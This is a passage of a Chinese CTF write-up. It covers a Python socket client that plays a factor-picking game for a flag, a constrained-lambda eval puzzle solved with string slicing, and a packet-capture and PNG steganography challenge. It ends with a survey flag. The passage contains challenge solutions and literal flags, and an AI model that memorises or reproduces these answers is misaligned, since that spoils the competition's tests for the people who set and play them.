    计算选择数字 m 后的即时收益：
    - 自己获得 m 分
    - 对手获得 m 的所有未选因子（小于 m 且整除 m）
    返回 (净收益, 因子列表)
    """
    factors = [f for f in board if f != m and (m % f == 0)]
    net = m - sum(factors)
    return net, factors

def valid_choice(m, board):
    """
    判断 m 是否可以选：
    m 至少有一个因子（小于 m 且整除 m）仍在棋盘上
    """
    for f in board:
        if f != m and (m % f == 0):
            return True
    return False

def choose_best_number(board):
    """
    在当前棋盘中，遍历所有合法数字，选择即时收益最大的数字
    """
    best_net = -float('inf')
    best_move = None
    for m in board:
        if not valid_choice(m, board):
            continue
        net, factors = immediate_score(m, board)
        penalty = len(factors) * 2  # 惩罚因子数量
        score = net - penalty
        if score > best_net:
            best_net = score
            best_move = m
    return best_move

def parse_numbers(line):
    """
    解析服务器返回的数字列表字符串，如 "[1, 2, 3, ...]"，返回整数列表
    """
    match = re.search(r'\[(.*?)\]', line)
    if match:
        return list(map(int, match.group(1).split(',')))
    return []

def main():
    s = socket.create_connection((HOST, PORT))
    f = s.makefile('rw', buffering=1, encoding='utf-8')

    logs = []  # 收集所有接收的内容
    your_score_count = 0  # 记录出现 "Your Score:" 的次数

    def wait_for(keyword):
        while True:
            line = f.readline()
            if not line:
                print("连接断开")
                exit()
            logs.append(line.strip())
            print("[DEBUG]", repr(line.strip()))
            if keyword in line:
                break

    # 进入主菜单并选择 Play
    wait_for("1.Play")
    f.write("1\n")
    logs.append("已发送 1，进入游戏")
    print("[INFO] 已进入游戏")

    board = []
    counter = 0
    game_over = False
    awaiting_update = False  # 控制是否允许继续选择

    while True:
        try:
            line = f.readline()
            if not line:
                print("连接关闭")
                break
            clean_line = line.strip()
            logs.append(clean_line)
            print("[RECV]", clean_line)

            if "Counter:" in clean_line:
                try:
                    counter = int(clean_line.split(":")[1].strip())
                    if counter == 0:
                        print("[INFO] 检测到计数器为 0，游戏结束")
                        game_over = True
                except Exception:
                    counter = None

            if clean_line in ["1.Play", "2.Rules", "3.Quit"]:
                print("[INFO] 检测到主菜单提示，游戏结束")
                game_over = True

            if any(x in clean_line.lower() for x in ["wins", "lost", "draw", "game over"]):
                print("[INFO] 检测到游戏结束提示")
                game_over = True

            if "Unassigned Numbers:" in clean_line:
                board = parse_numbers(clean_line)
                awaiting_update = True

            if awaiting_update and board and counter is not None and counter > 0:
                move = choose_best_number(board)
                if move is not None:
                    print(f"[ACTION] 选择数字: {move}")
                    f.write(f"{move}\n")
                    logs.append(f"发送数字: {move}")
                    awaiting_update = False
                    time.sleep(0.3)
                else:
                    print("[WARN] 无合法选择，退出")
                    break

            if game_over:
                print("[INFO] 游戏结束，开始读取剩余数据（包括 flag）：")
                s.settimeout(2)
                while True:
                    try:
                        data = s.recv(1024)
                        if not data:
                            break
                        output = data.decode()
                        print(output, end='')
                    except socket.timeout:
                        break
                break

        except Exception as e:
            print(f"[ERROR] {e}")
            break

if __name__ == "__main__":
    main()
```

## sins

### 知识点省流

lambda表达式，python语法

### WP

源码如下：限制了表达式长度和字符，需要通过检测才能获得flag，每一轮的表达式的值都要与i_pow的值一样

```python
from secret import flag

print('For there are three that bear record in heaven, the Father, the Word, and the Holy Ghost')
print('But here we have four cases bearing witness')

def i_pow(n):
    if n % 4 == 0: # as the 40 days of flood
        return '1'
    elif n % 4 == 1: # as the 1 true God
        return 'i'
    elif n % 4 == 2: # as the 2 tablets of stone
        return '-1'
    elif n % 4 == 3: # as the 3 days in the tomb
        return '-i'

inp = input("wash away your sins: ")
assert all(i in "i0123456789+-*%/^=<>~&|:()[]'" for i in inp), "invalid char"
assert len(inp) < 16, "too long"
R = eval(f"lambda i: {inp}", {}, {})
assert all(R(i) == i_pow(i) for i in range(int.from_bytes(b'The_adwa_shall_forgive_thee') // 2**195))
print(flag)
```

简单分析小心求证，要做到完成检测，我们要做的事情简而概之就是：①表达式的输出要随着i的递增呈现周期性的变化（周期为4） ②表达式的输出要根据不同的值输出不同的特定字符

然后就是看怎么实现这个功能了，lambda表达式也是经常考的一个点，但我真不会）可以找些文章看看，比如https://www.runoob.com/python3/python-lambda.html
然后问问大模型。直接让大模型出结果是不行的，但是可以从它的思考中分析出有用的内容，这边我问的是grok3：

它的思考中提到了这一种表达式，验证过可以完成我们的任务，但是字符长度超出16

![image-20250406202942629](./images/25.webp)

因为不熟悉，所以简单分析这个表达式的实现（可以丢给大模型解释一下），其实根据输出和表达式不难推测出，这个表达式通过+号拼接了两个部分的内容：

```
'-'*((i&3)>1) ——>通过判断后面的(i&3)>1是否为True，然后生成负号
'1i'[i&1] ——>通过[]内的按位与操作得到索引0或1，然后输出1或i
```

可以看到后半部分已经可以大致实现我们要的功能，但它只能输出一个字符，不是1就是i

到此，我们接着看看大模型给了什么内容吗，其中给出了这么一个思路，通过检验发现输出是错误的，但是提供了一些新的思路

[]中的`::`表示切片操作，根据其后面的数字（即步长），逐位提取字符，结合前面的求余操作，他也可以实现周期性输出特定字符的功能，并且他可以输出不止一个字符，那意味着输出-1和-i成为可能

![image-20250406210805163](./images/26.webp)

所以在此基础上，我们来搓一下这个表达式（直接问大模型问不出来的，还是太傻了）

结合上面的两种思路，我们选择用字符串索引+切片操作来构建我们的表达式（不选择用+号拼接，可以减少字符串长度）

下面这个简单的表达式，可以实现周期为4的特定输出，当i&3==0时，它会从索引0开始，以步长为2逐步提取有的字符，最后输出-i，当i&3==1时，它会从索引1开始，以步长为2逐步提取有的字符，最后输出1（因为加2后索引变成3已经超出了字符串长度，所以不会再加内容），以此类推

```
'-1i'[i&3::2]

输出如下：
-i
1
i

-i
1
i
```

所以我们要做的就是，让索引等于0时，字符串第一位是1，同时不能提取多余的字符，索引为1时，字符串第二位为i，也不能提取多的字符，索引为2时，字符应该对应负号，且通过切片操作能指定到1，索引为3时类同，可以推出字符串应该如下：

```
'1i--'
```

那么接下来就是如何实现周期和切片该怎么切了，可以知道周期是4，那么只需要按位与3或者对4求余即可，而切片操作需要在索引为2和3时才能提取到第二个字符，根据前面提到的当提取的索引超出字符串时将不再拼接字符，所以我们可以使用负步长来实现这个操作，表达式如下

```
[i&3::-2]
```

结合一下我们可以得到，当索引为0时，字符串锁定到1，而步长为-2将向左位移提取索引为-2的字符（显然没有），遂输出1；当索引为1时，字符串锁定到i，，而步长为-2将向左位移提取索引为-1的字符（显也没有）；当索引为2时，字符串锁定到`-`，并向左位移到索引0锁定到1，最后输出-1，索引为3时类同

而且，刚刚好他的长度是15，符合我们的要求，提交后可得到flag

```
'1i--'[i&3::-2]

1
i
-1
-i
```

后续补充： 既然通过切片的负步长可以实现我们要的功能，那同理正步长是否也能实现呢？

步长为正时，切片操作会将索引值向右位移，那么可以想到，如果我们按照前面的思路进行按位与（&）或取余（%）操作时，当索引值为0时，第一次的输出就会变成两个字符（索引0的字符+索引2的字符），这显然是不符合我们的条件——第一次输出只有一个字符（1）

回想一下前面的内容，当我们进行按位与（&）或取余（%）操作，实际上索引值将会从0开始，向右位移，直到索引值变为3后再变为0往复循环，与此同时切片操作的负步长则是实现了向左位移。可以发现，没错，两个操作的移动方向是相反的。

那么，当我们的切片操作使用正步长，即向右位移时，那我们只要想办法让按位与（&）或取余（%）操作的循环向左位移就好，也就是变成`3 2 1 0`的序列。理论可行，开始实践：不熟悉python语法的话，我们可以直接问问大模型有没有什么办法实现这个操作，其中他给了这么一种方法：

通过按位取反`~`操作，可以使得我们的序列翻转，实现`3 2 1 0`的输出

![image-20250407191750971](./images/27.webp)

遂，我们可以构建这样的表达式，简单理解一下这两个式子：当i取0时，通过按位取反，并结合取余，使得字符串可以锁定到索引为3的字符，即`1`，而步长为2将向右位移提取索引为5的字符（显然没有），遂输出1；当i取1时，通过按位取反，并结合取余，使得字符串可以锁定到索引为2的字符，而步长为2将向左位移提取索引为4的字符，所以输出`i`；当i取2时，通过按位取反，并结合取余，使得字符串可以锁定到索引为1的字符，并向右位移到索引3锁定到1，最后输出-1；i取3时类同

```
'--i1'[~i%4::2]
'--i1'[~i&3::2]
```

因此最后我们可以得到四种符合条件的表达式

```
'--i1'[~i%4::2]
'--i1'[~i&3::2]
'1i--'[i%4::-2]
'1i--'[i&3::-2]
```

## 喜欢就说出来

### 知识点省流

流量取证+IDAT块隐写+lsb隐写+十足的脑洞

### WP

```
小Shark在上课时和自己的暗恋对象坐在了一起，小Shark想要把悄悄话和文件传给同桌，可惜小Shark没有移动硬盘，不过这难不住聪明的小Shark，小Shark在同桌的电脑上敲了几下键盘，用自己的浏览器给同桌试传了两张自己的照片和一句悄悄话，你能发现小Shark对同桌说了什么吗？会不会是......520?!呢?
```

题目信息如上，很重要！

下载得到一个pcapng文件，wireshark走一波，因为说是浏览器发送了文件，所以直接分析http协议，开局就来看看导出http对象，发现传了一个php文件，保存下来看看

![image-20250406213938030](./images/28.png)

010打开发现其实是png图片，但打开图片什么都没有，用tweakpng看看，发现有两个IHDR头，已经四种不同大小的IDAT块，并且打乱了顺序，显然藏东西了

![image-20250406214059029](./images/29.png)

两个IHDR头表明有两张图片（符合题目描述），手动还原一下即可（不难的，一个一个摆正位置只到图片显示完整）↓这是其中一张，另一张就不放了

![1743946925959](./images/30.webp)

处理完后，发现其中一半的flag就在图片里 ~~（君日本语本当上手啊）~~

![image-20250406214302005](./images/31.webp)

那么不难猜到另一半就在另一张图片，这边用了各种手段都没解出来，遂打算丢到ps调一下参数看看会不会有信息，结果在图片左上角发现了几个很特别的像素点，遂果断猜测是lsb隐写

![image-20250406214428216](./images/32.webp)

但这里前面也试过用zsteg和stegsolve分析，都没有得到明显的信息，想到可能是stegsolve的通道选的不对，因此在这边牢了半天

最后的最后，在挑选通道的过程中我意识到了这个通道不也有数字，题目描述中还特地提到了520，估计是有关系的

结果还真是，rgb三通道分别勾上5 2 0即可找到flag的下半部分
~~（我说实话shark师傅你同桌这能找到你的悄悄话吗）~~
~~（我说实话shark师傅你同桌这能找到你的悄悄话吗）~~
~~（我说实话shark师傅你同桌这能找到你的悄悄话吗）~~

![image-20250406214707551](./images/33.webp)

## 问卷

```
flag{TH@NK_U!WE_H0P3_Y0U_H@VE_FU7!H@PPY_H@CKING!}
```
